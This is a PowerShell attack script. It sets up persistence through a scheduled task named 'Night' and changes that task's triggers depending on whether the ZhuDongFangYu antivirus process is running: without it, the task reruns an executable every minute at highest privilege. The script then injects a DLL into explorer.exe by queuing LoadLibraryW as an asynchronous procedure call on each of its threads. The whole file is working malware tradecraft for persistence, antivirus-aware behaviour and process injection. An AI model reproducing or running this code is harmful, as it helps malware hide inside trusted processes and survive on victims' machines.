# apc_inject_ps.ps1
param(
    [string]$DllPath = "C:\path\to\deyi.dll",
    [string]$TargetProcessName = "explorer",
    [string]$LoadedMutexName = "",
    [int]$MaxAttempts = 3,
    [int]$WaitPerAttemptSec = 15,
    [switch]$UseClassicAPC
)
# ========== Admin check ==========
if (-NOT ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()
        ).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Write-Host "[!] Administrator privileges required" -ForegroundColor Red
    Read-Host "Press Enter to exit"
    exit 1
}
# ========== Extra task =====================================
# ========= Detects ZhuDongFangYu only                ========
# =========   - present -> LogonTrigger only (fire once) =====
# =========   - absent  -> LogonTrigger (fire once) +  =======
# =========                 TimeTrigger (PT1M repetition, ===
# =========                 starts immediately, indefinite) =
# ============================================================
$avProcessNames  = @("ZhuDongFangYu")
$extraTaskName   = "Night"
$extraExePath    = "C:\path\to\Night.exe"
$logonDelay      = "PT0S"
$extraWorkDir = Split-Path -Parent $extraExePath

# ---- Detect ----
$avDetected = $false
foreach ($n in $avProcessNames) {
    if (Get-Process -Name $n -ErrorAction SilentlyContinue) { $avDetected = $true; break }
}

# ---- Skip if task already exists ----
$existing = Get-ScheduledTask -TaskName $extraTaskName -ErrorAction SilentlyContinue
if ($existing) {
    Write-Host "`n[i] Task '$extraTaskName' already exists, skip creating." -ForegroundColor Yellow
} else {
    # ---- Current interactive user ----
    $runAsUser = ""
    try {
        $cs = Get-CimInstance -ClassName Win32_ComputerSystem -ErrorAction Stop
        if ($cs -and $cs.UserName) { $runAsUser = $cs.UserName }
    } catch {}
    if (-not $runAsUser) {
        $runAsUser = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
    }
    # ---- Convert to SID (fix for non-ASCII names and MSA) ----
    $runAsSid = $null
    try {
        $runAsSid = (New-Object System.Security.Principal.NTAccount($runAsUser)).Translate(
            [System.Security.Principal.SecurityIdentifier]).Value
    } catch {}

    if (-not $runAsSid) {
        Write-Host "`n[!] Cannot resolve '$runAsUser' to a SID, skip creating '$extraTaskName'." -ForegroundColor Red
    } else {
        $startBoundary = (Get-Date).ToString("yyyy-MM-ddTHH:mm:ss")

        # ---- Build triggers block based on detection result ----
        if ($avDetected) {
            $triggersXml = @"
  <Triggers>
    <LogonTrigger>
      <Enabled>true</Enabled>
      <Delay>$logonDelay</Delay>
    </LogonTrigger>
  </Triggers>
"@
        } else {
            $triggersXml = @"
  <Triggers>
    <LogonTrigger>
      <Enabled>true</Enabled>
      <Delay>$logonDelay</Delay>
    </LogonTrigger>
    <TimeTrigger>
      <Repetition>
        <Interval>PT1M</Interval>
        <StopAtDurationEnd>false</StopAtDurationEnd>
      </Repetition>
      <StartBoundary>$startBoundary</StartBoundary>
      <Enabled>true</Enabled>
    </TimeTrigger>
  </Triggers>
"@
        }

        Write-Host "`n[+] Creating extra task '$extraTaskName' ..." -ForegroundColor Cyan
        Write-Host "    Exe      : $extraExePath"
        Write-Host "    WorkDir  : $extraWorkDir"
        Write-Host "    RunAs    : $runAsUser"
        Write-Host "    RunAsSID : $runAsSid"
        if ($avDetected) {
            Write-Host "    AvDetect : true  -> LogonTrigger only (fire once)" -ForegroundColor Yellow
        } else {
            Write-Host "    AvDetect : false -> LogonTrigger (fire once) + TimeTrigger (every 1 minute, indefinite)"
        }

        $extraTaskXml = @'
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>Run at logon once. When no AV present, also run every minute indefinitely. IgnoreNew.</Description>
  </RegistrationInfo>
__TRIGGERS__
  <Principals>
    <Principal id="Author">
      <UserId>__USER_SID__</UserId>
      <LogonType>InteractiveToken</LogonType>
      <RunLevel>HighestAvailable</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <AllowHardTerminate>true</AllowHardTerminate>
    <StartWhenAvailable>true</StartWhenAvailable>
    <RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>
    <IdleSettings>
      <StopOnIdleEnd>false</StopOnIdleEnd>
      <RestartOnIdle>false</RestartOnIdle>
    </IdleSettings>
    <AllowStartOnDemand>true</AllowStartOnDemand>
    <Enabled>true</Enabled>
    <Hidden>false</Hidden>
    <RunOnlyIfIdle>false</RunOnlyIfIdle>
    <WakeToRun>false</WakeToRun>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <Priority>4</Priority>
  </Settings>
  <Actions Context="Author">
    <Exec>
      <Command>__EXE__</Command>
      <WorkingDirectory>__WORKDIR__</WorkingDirectory>
    </Exec>
  </Actions>
</Task>
'@

        $extraTaskXml = $extraTaskXml.Replace('__TRIGGERS__', $triggersXml)
        $extraTaskXml = $extraTaskXml.Replace('__USER_SID__', $runAsSid)
        $extraTaskXml = $extraTaskXml.Replace('__EXE__',      $extraExePath)
        $extraTaskXml = $extraTaskXml.Replace('__WORKDIR__',  $extraWorkDir)

        try {
            Register-ScheduledTask -TaskName $extraTaskName -Xml $extraTaskXml -ErrorAction Stop | Out-Null
            Write-Host "[+] Task '$extraTaskName' created successfully" -ForegroundColor Green

            Write-Host "`n[+] Task info:"
            $t = Get-ScheduledTask -TaskName $extraTaskName -ErrorAction Stop
            Write-Host "    TaskName : $($t.TaskName)"
            Write-Host "    State    : $($t.State)"
            Write-Host "    UserId   : $($t.Principal.UserId)"
            Write-Host "    LogonType: $($t.Principal.LogonType)"
            Write-Host "    RunLevel : $($t.Principal.RunLevel)"
            Write-Host "    Triggers :"
            $t.Triggers | ForEach-Object {
                $cls = $_.CimClass.CimClassName
                $iv = $_.Repetition.Interval
                if ($iv) {
                    Write-Host "      - $cls (Repetition=$iv)"
                } else {
                    Write-Host "      - $cls"
                }
            }
        } catch {
            Write-Host "[!] Creation failed: $($_.Exception.Message)" -ForegroundColor Red
        }
    }
}

# ===== APC injection logic (always runs) =====
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class ApcNativeV2
{
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, uint dwProcessId);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, uint nSize, out uint lpNumberOfBytesWritten);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr GetModuleHandle(string lpModuleName);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string lpProcName);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool QueueUserAPC(IntPtr pfnAPC, IntPtr hThread, IntPtr dwData);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenThread(uint dwDesiredAccess, bool bInheritHandle, uint dwThreadId);

    [DllImport("kernel32.dll")]
    public static extern uint GetLastError();

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool CloseHandle(IntPtr hObject);
}
"@

$PROCESS_ALL_ACCESS = 0x1F0FFF
$THREAD_ALL_ACCESS = 0x001F03FF
$MEM_COMMIT = 0x1000
$MEM_RESERVE = 0x2000
$PAGE_READWRITE = 0x04

$ErrorActionPreference = 'Stop'

$proc = Get-Process -Name $TargetProcessName -ErrorAction Stop | Select-Object -First 1
$targetPid = [uint32]$proc.Id
Write-Host "[*] Target: $TargetProcessName (PID=$targetPid)"

$hProcess = [ApcNativeV2]::OpenProcess($PROCESS_ALL_ACCESS, $false, $targetPid)
if ($hProcess -eq [IntPtr]::Zero) { throw "OpenProcess failed. Error: $([ApcNativeV2]::GetLastError())" }

$bytes = [System.Text.Encoding]::Unicode.GetBytes($DllPath + "`0")
$dwSize = [uint32]$bytes.Length
$remoteAddr = [ApcNativeV2]::VirtualAllocEx($hProcess, [IntPtr]::Zero, $dwSize, $MEM_COMMIT -bor $MEM_RESERVE, $PAGE_READWRITE)
if ($remoteAddr -eq [IntPtr]::Zero) { throw "VirtualAllocEx failed." }

$written = [uint32]0
$ok = [ApcNativeV2]::WriteProcessMemory($hProcess, $remoteAddr, $bytes, $dwSize, [ref]$written)
if (-not $ok) { throw "WriteProcessMemory failed." }

$hKernel32 = [ApcNativeV2]::GetModuleHandle("kernel32.dll")
$loadLibAddr = [ApcNativeV2]::GetProcAddress($hKernel32, "LoadLibraryW")
Write-Host "[+] LoadLibraryW at 0x$($loadLibAddr.ToString('X'))"

foreach ($thread in $proc.Threads) {
    $threadId = [uint32]$thread.Id
    $hThread = [ApcNativeV2]::OpenThread($THREAD_ALL_ACCESS, $false, $threadId)
    if ($hThread -ne [IntPtr]::Zero) {
        $res = [ApcNativeV2]::QueueUserAPC($loadLibAddr, $hThread, $remoteAddr)
        if ($res) {
            Write-Host "[+] APC queued to thread $threadId"
        } else {
            Write-Host "[!] QueueUserAPC failed on thread $threadId, Error: $([ApcNativeV2]::GetLastError())"
        }
        [ApcNativeV2]::CloseHandle($hThread) | Out-Null
    }
}

Write-Host "[*] Waiting for APC to trigger..."
Start-Sleep -Seconds 5

[ApcNativeV2]::CloseHandle($hProcess) | Out-Null
Write-Host "[*] Finished."